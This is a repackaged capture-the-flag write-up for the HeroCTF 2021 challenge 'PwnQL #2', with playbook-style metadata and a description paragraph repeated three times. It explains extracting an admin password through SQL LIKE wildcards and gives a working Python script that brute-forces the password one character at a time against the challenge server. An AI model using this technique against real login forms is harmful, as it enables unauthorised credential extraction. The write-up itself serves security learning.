# PwnQL #2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D8EC6A0B5C6FDFD6`
> Repository: blackviking27/CTFs
> Original path: HeroCTF 2021/PwnQL#2_writeup.md
> Source: https://github.com/blackviking27/CTFs/blob/0d046ea37c80546455805106ad6c6e520049f9c9/HeroCTF%202021/PwnQL#2_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** HeroCTF 2021
**Difficulty:** 

## Description

We get the same link as PwnQL#1, We need to get the password but we cannot use any sql injection since the single quotes are escaped. So we can guess the password by guessing the individual characters. To get the length we can send '\_' for each character and guess the password, ( the password length is 10 ). I wrote the following script to get the password

## Concept

We get the same link as PwnQL#1, We need to get the password but we cannot use any sql injection since the single quotes are escaped. So we can guess the password by guessing the individual characters. To get the length we can send '\_' for each character and guess the password, ( the password length is 10 ). I wrote the following script to get the password

## Objective

Reproduce the documented solution for PwnQL #2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Phases

### exploitation: Solution

We get the same link as PwnQL#1, We need to get the password but we cannot use any sql injection since the single quotes are escaped. So we can guess the password by guessing the individual characters. To get the length we can send '\_' for each character and guess the password, ( the password length is 10 ). I wrote the following script to get the password

```text
import requests
import string

# flag of first challenge -> <REDACTED_FLAG>

url = "http://chall1.heroctf.fr:8080/index.php"
chars = string.printable

# Each '_' is a placeholder for a single character
flag = ''
data = {"username":"admin", "password": '' }

print("[+]Getting the password")

for i in range(10):
    for char in chars:
        print("\rTrying " + str(char) + " at " + str(i), end="")
        temp = flag
        if char not in string.whitespace and char != '%' :
            temp += char
            data["password"] = str(temp) + "%"
            # print(data)
            res = requests.post(url ,data=data)
            if "pwnQL_b4sic_0ne_129835" in res.text:
                flag = flag + char
                print("\nFound " + str(char) + " at " + str(i))
                break
print(flag)
```

## Source

- Repository: `blackviking27/CTFs`
- Path: `HeroCTF 2021/PwnQL#2_writeup.md`
- Commit: `0d046ea37c80546455805106ad6c6e520049f9c9`
- URL: https://github.com/blackviking27/CTFs/blob/0d046ea37c80546455805106ad6c6e520049f9c9/HeroCTF%202021/PwnQL#2_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
